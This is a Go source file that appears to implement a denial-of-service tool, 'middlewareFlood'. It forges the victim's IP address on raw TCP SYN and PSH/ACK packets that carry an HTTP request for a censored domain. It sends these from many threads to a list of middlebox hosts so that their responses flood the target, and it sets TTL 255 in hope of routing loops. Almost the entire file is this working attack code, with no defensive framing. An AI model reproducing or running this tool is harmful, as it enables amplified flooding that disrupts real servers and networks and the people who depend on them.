package middlewareFlood

import (
	"fmt"
	"io"
	"math/rand"
	"net"
	"os"
	"sync"
	"time"

	"github.com/google/gopacket"
	"github.com/google/gopacket/layers"
	"golang.org/x/net/ipv4"
)

var wg sync.WaitGroup

func DOS(target string, port int, threads int, middlewareHosts string, duration int) {

	// get ip from domain
	targetaddr, err := net.ResolveTCPAddr("tcp", target+":"+fmt.Sprint(port))
	if err != nil {
		fmt.Println(err)
		os.Exit(1)
	}
	//targetipport := target + ":" + fmt.Sprint(port)

	//srcAddr := &net.IPAddr{IP: net.ParseIP("0.0.0.0")}
	// run for 60 seconds
	ticker := time.NewTicker(time.Duration(duration) * time.Second)

	// get middleware hosts from json file
	middlewareHostsList := getMiddlewareHosts(middlewareHosts)

	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				select {
				case <-ticker.C:
					return
				default:

					var (
						ipHeader   *ipv4.Header
						packetConn net.PacketConn
						rawConn    *ipv4.RawConn
					)

					//macAddrs := getMacAddrs()
					payload := getRandomPayload()

					// loop for every host in middlewareHostsList
					for _, middlewareHost := range middlewareHostsList {

						sendSynPacket(targetaddr, middlewareHost)

						tcpPacket := buildTcpPacket(targetaddr.Port, 80)
						ipPacket := buildIpPacket(targetaddr.IP.String(), middlewareHost)

						if err = tcpPacket.SetNetworkLayerForChecksum(ipPacket); err != nil {
							fmt.Println(err)
							return
						}

						ipHeaderBuf := gopacket.NewSerializeBuffer()
						opts := gopacket.SerializeOptions{
							FixLengths:       true,
							ComputeChecksums: true,
						}

						if err = ipPacket.SerializeTo(ipHeaderBuf, opts); err != nil {
							fmt.Println(err)
							return
						}

						if ipHeader, err = ipv4.ParseHeader(ipHeaderBuf.Bytes()); err != nil {
							fmt.Println(err)
							return
						}

						//ethernetLayer := buildEthernetPacket(macAddrs[rand.Intn(len(macAddrs))], macAddrs[rand.Intn(len(macAddrs))])

						tcpPayloadBuf := gopacket.NewSerializeBuffer()
						pyl := gopacket.Payload(payload)

						if err = gopacket.SerializeLayers(tcpPayloadBuf, opts, tcpPacket, pyl); err != nil {
							fmt.Println(err)
							return
						}

						// send packet
						if packetConn, err = net.ListenPacket("ip4:tcp", "0.0.0.0"); err != nil {
							fmt.Println(err)
							return
						}

						if rawConn, err = ipv4.NewRawConn(packetConn); err != nil {
							fmt.Println(err)
							return
						}

						if err = rawConn.WriteTo(ipHeader, tcpPayloadBuf.Bytes(), nil); err != nil {
							fmt.Println(err)
							return
						}
					}

				}
			}
		}()
	}
	wg.Wait()

}

func getMiddlewareHosts(middlewareHosts string) []string {
	// open ips.txt and read all ips
	file, err := os.Open(middlewareHosts)
	if err != nil {
		fmt.Println(err)
		os.Exit(1)
	}
	defer file.Close()

	var middlewareHostsList []string

	// read file line by line
	for {
		var middlewareHost string
		_, err := fmt.Fscanln(file, &middlewareHost)
		if err == io.EOF {
			break
		} else if err != nil {
			fmt.Println(err)
			os.Exit(1)
		}
		middlewareHostsList = append(middlewareHostsList, middlewareHost)
	}

	return middlewareHostsList
}

func sendSynPacket(targetaddr *net.TCPAddr, middlewareHost string) {
	var (
		ipHeader   *ipv4.Header
		packetConn net.PacketConn
		rawConn    *ipv4.RawConn
	)
	err := error(nil)
	tcpPacket := buildSynTcpPacket(targetaddr.Port, 80)
	ipPacket := buildIpPacket(targetaddr.IP.String(), middlewareHost)

	if err = tcpPacket.SetNetworkLayerForChecksum(ipPacket); err != nil {
		fmt.Println(err)
		return
	}

	ipHeaderBuf := gopacket.NewSerializeBuffer()
	opts := gopacket.SerializeOptions{
		FixLengths:       true,
		ComputeChecksums: true,
	}

	if err = ipPacket.SerializeTo(ipHeaderBuf, opts); err != nil {
		fmt.Println(err)
		return
	}

	if ipHeader, err = ipv4.ParseHeader(ipHeaderBuf.Bytes()); err != nil {
		fmt.Println(err)
		return
	}

	//ethernetLayer := buildEthernetPacket(macAddrs[rand.Intn(len(macAddrs))], macAddrs[rand.Intn(len(macAddrs))])

	tcpPayloadBuf := gopacket.NewSerializeBuffer()

	if err = gopacket.SerializeLayers(tcpPayloadBuf, opts, tcpPacket); err != nil {
		fmt.Println(err)
		return
	}

	// send packet
	if packetConn, err = net.ListenPacket("ip4:tcp", "0.0.0.0"); err != nil {
		fmt.Println(err)
		return
	}

	if rawConn, err = ipv4.NewRawConn(packetConn); err != nil {
		fmt.Println(err)
		return
	}

	if err = rawConn.WriteTo(ipHeader, tcpPayloadBuf.Bytes(), nil); err != nil {
		fmt.Println(err)
		return
	}

}

// generate a random public IP address

func buildIpPacket(srcIpStr, dstIpStr string) *layers.IPv4 {
	return &layers.IPv4{
		SrcIP:   net.ParseIP(srcIpStr).To4(),
		DstIP:   net.ParseIP(dstIpStr).To4(),
		Version: 4,
		// max TTL for possible infinite loop
		TTL:      255,
		Protocol: layers.IPProtocolTCP,
	}
}

func buildTcpPacket(srcPort, dstPort int) *layers.TCP {

	return &layers.TCP{
		SrcPort: layers.TCPPort(srcPort),
		DstPort: layers.TCPPort(dstPort),
		//Window:  1505,
		Window: 14600,
		// Urgent:  0,
		//Seq:     11050,
		Seq: 1105024979,
		Ack: 1,
		SYN: false,
		ACK: true,
		PSH: true,
	}
}

func buildSynTcpPacket(srcPort, dstPort int) *layers.TCP {

	return &layers.TCP{
		SrcPort: layers.TCPPort(srcPort),
		DstPort: layers.TCPPort(dstPort),
		//Window:  1505,
		Window: 14600,
		// Urgent:  0,
		//Seq:     11050,
		Seq: 1105024978,
		SYN: true,
		ACK: false,
	}
}

func getRandomPayload() []byte {
	// create HTTP GET request payload
	payload := []byte("GET / HTTP/1.1\r\nHost: www.youporn.com\r\n\r\n")
	return payload
}

func getIps() []string {
	ips := make([]string, 0)
	for i := 0; i < 20; i++ {
		ips = append(ips, fmt.Sprintf("%d.%d.%d.%d", rand.Intn(256), rand.Intn(256),
			rand.Intn(256), rand.Intn(256)))
	}

	return ips
}

func getPorts() []int {
	ports := make([]int, 0)
	for i := 1024; i <= 65535; i++ {
		ports = append(ports, i)
	}

	return ports
}
